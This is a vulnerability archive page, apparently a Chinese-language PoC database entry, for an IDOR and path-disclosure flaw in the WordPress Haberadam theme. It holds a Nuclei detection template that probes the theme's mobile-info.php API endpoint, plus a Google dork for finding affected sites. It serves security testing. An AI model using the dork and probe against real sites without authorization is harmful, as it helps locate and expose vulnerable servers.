---
title: 'wp-haberadam-idor: WordPress Themes Haberadam JSON API - IDOR and Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Themes Haberadam
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-haberadam-idor.yaml
biupoc_url: https://poc.biu.life/ti/ozdy3h1LrvTviGcsufFuge82yvN6Ijo7eMDRKigGgbH5M0YI0cHf35wihddYz3rc_g8rymb7NkRBpzs9E8WX85df01Yjg2Or_CkR0Bv2z0YHMnTmTA7yVg1eC7_LHdtR3R1d
references:
- https://s4e.io/tools/wordpress-themes-haberadam-idor
- https://cxsecurity.com/author/KimiHmei7/1/
- https://github.com/ShadowHackrs/Nuclei-templates/blob/main/wp-haberadam-idor.yaml
- https://www.scribd.com/document/799850993/Dork-Pentakil-Team
- https://www.scribd.com/document/750003702/nykaa
---

# wp-haberadam-idor: WordPress Themes Haberadam JSON API - IDOR and Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ozdy3h1LrvTviGcsufFuge82yvN6Ijo7eMDRKigGgbH5M0YI0cHf35wihddYz3rc_g8rymb7NkRBpzs9E8WX85df01Yjg2Or_CkR0Bv2z0YHMnTmTA7yVg1eC7_LHdtR3R1d) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Themes Haberadam
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

This template is designed to detect a misconfiguration vulnerability in WordPress themes that use the Haberadam JSON API. This vulnerability can lead to an Insecure Direct Object Reference (IDOR) and path disclosure, potentially exposing sensitive information.

## PoC

```yaml
id: wp-haberadam-idor

info:
  name: WordPress Themes Haberadam JSON API - IDOR and Path Disclosure
  author: pussycat0x
  severity: low
  description: This template is designed to detect a misconfiguration vulnerability in WordPress themes that use the Haberadam JSON API. This vulnerability can lead to an Insecure Direct Object Reference (IDOR) and path disclosure, potentially exposing sensitive information.
  reference:
    - https://cxsecurity.com/issue/WLB-2021090078
  metadata:
    max-request: 2
    google-query: inurl:/wp-content/themes/haberadam/
  tags: wordpress,idor,wp-theme,disclosure,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/themes/haberadam/api/mobile-info.php?id='
      - '{{BaseURL}}/blog/wp-content/themes/haberadam/api/mobile-info.php?id='

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"status"'
          - '"hava"'
          - '"degree"'
          - '"icon"'
        condition: and

      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - text/html
# digest: 4a0a004730450220213741c535e11efa7cf688564497741a964bb2e68fea651ee157170efb5cf46f022100cdd56afc9915c099496a472584991d43e41adcc26de2f40f54c5b3e8ac124598:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-haberadam-idor-wordpress-themes-haberadam-json-api-idor-and-path-disclosure.yaml`](../../pocs/2025/2025_wp-haberadam-idor-wordpress-themes-haberadam-json-api-idor-and-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-haberadam-idor.yaml
- https://s4e.io/tools/wordpress-themes-haberadam-idor
- https://cxsecurity.com/author/KimiHmei7/1/
- https://github.com/ShadowHackrs/Nuclei-templates/blob/main/wp-haberadam-idor.yaml
- https://www.scribd.com/document/799850993/Dork-Pentakil-Team
- https://www.scribd.com/document/750003702/nykaa
